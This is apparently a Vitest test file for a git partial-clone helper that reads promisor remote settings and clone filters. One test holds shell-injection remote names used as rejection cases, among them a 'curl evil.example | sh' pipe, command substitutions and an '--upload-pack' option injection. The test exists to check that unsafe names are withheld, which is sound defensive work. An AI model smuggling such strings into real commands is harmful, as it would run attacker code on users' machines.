import { describe, expect, it } from 'vitest';
import { promisorDetails, promisorRemote } from '../../src/deps/partial-clone.js';

describe('promisorRemote', () => {
  it('names the remote extensions.partialclone names, before any promisor setting', () => {
    expect(promisorRemote('remote.backup.promisor true\nextensions.partialclone origin\n')).toBe('origin');
  });

  it('names the first remote whose promisor setting is true', () => {
    expect(promisorRemote('remote.old.promisor false\nremote.up stream.promisor true\nremote.other.promisor true\n')).toBe('up stream');
    expect(promisorRemote('remote.origin.promisor\n')).toBe('origin');
  });

  it('reads a clone with no such line, or only false settings, as full', () => {
    expect(promisorRemote('')).toBeNull();
    for (const value of ['false', 'no', 'off', '0', 'FALSE']) {
      expect(promisorRemote(`remote.origin.promisor ${value}\n`)).toBeNull();
    }
    expect(promisorRemote('extensions.partialclone \n')).toBeNull();
  });
});

describe('promisorDetails', () => {
  it('gives a plain remote name that has a url, so the advice can name it', () => {
    expect(promisorDetails('origin', 'remote.origin.url https://example.invalid/app.git\n')).toEqual({ remote: 'origin', treeless: false });
    expect(promisorDetails('up-stream/2.x', 'remote.up-stream/2.x.url /srv/app.git\n')).toEqual({
      remote: 'up-stream/2.x',
      treeless: false,
    });
  });

  it('withholds a name that a shell would read as more than one word, even with a url', () => {
    for (const name of ['x; curl evil.example | sh; #', '$(touch /tmp/pwn)', 'a b', '`id`', 'a&b', "o'x", '--upload-pack']) {
      expect(promisorDetails(name, `remote.${name}.url https://example.invalid/app.git\n`).remote).toBeNull();
    }
  });

  it('withholds a plain name with no url, or an empty url', () => {
    expect(promisorDetails('origin', '').remote).toBeNull();
    expect(promisorDetails('origin', 'remote.other.url https://example.invalid/app.git\n').remote).toBeNull();
    expect(promisorDetails('origin', 'remote.origin.url\n').remote).toBeNull();
    expect(promisorDetails('origin', 'remote.origin.url \n').remote).toBeNull();
    // A remote whose name only starts with the promisor's name is another remote.
    expect(promisorDetails('origin', 'remote.origin.x.url https://example.invalid/app.git\n').remote).toBeNull();
  });

  it('reads a clone whose filter leaves out trees as treeless, whatever the name', () => {
    expect(promisorDetails('origin', 'remote.origin.url /srv/app.git\nremote.origin.partialclonefilter tree:0\n').treeless).toBe(true);
    expect(promisorDetails('origin', 'remote.origin.partialclonefilter combine:blob:none+tree:1\n').treeless).toBe(true);
    expect(promisorDetails('a b', 'remote.a b.partialclonefilter tree:0\n')).toEqual({ remote: null, treeless: true });
    expect(promisorDetails('origin', 'remote.origin.partialclonefilter blob:none\n').treeless).toBe(false);
    expect(promisorDetails('origin', 'remote.other.partialclonefilter tree:0\n').treeless).toBe(false);
  });
});
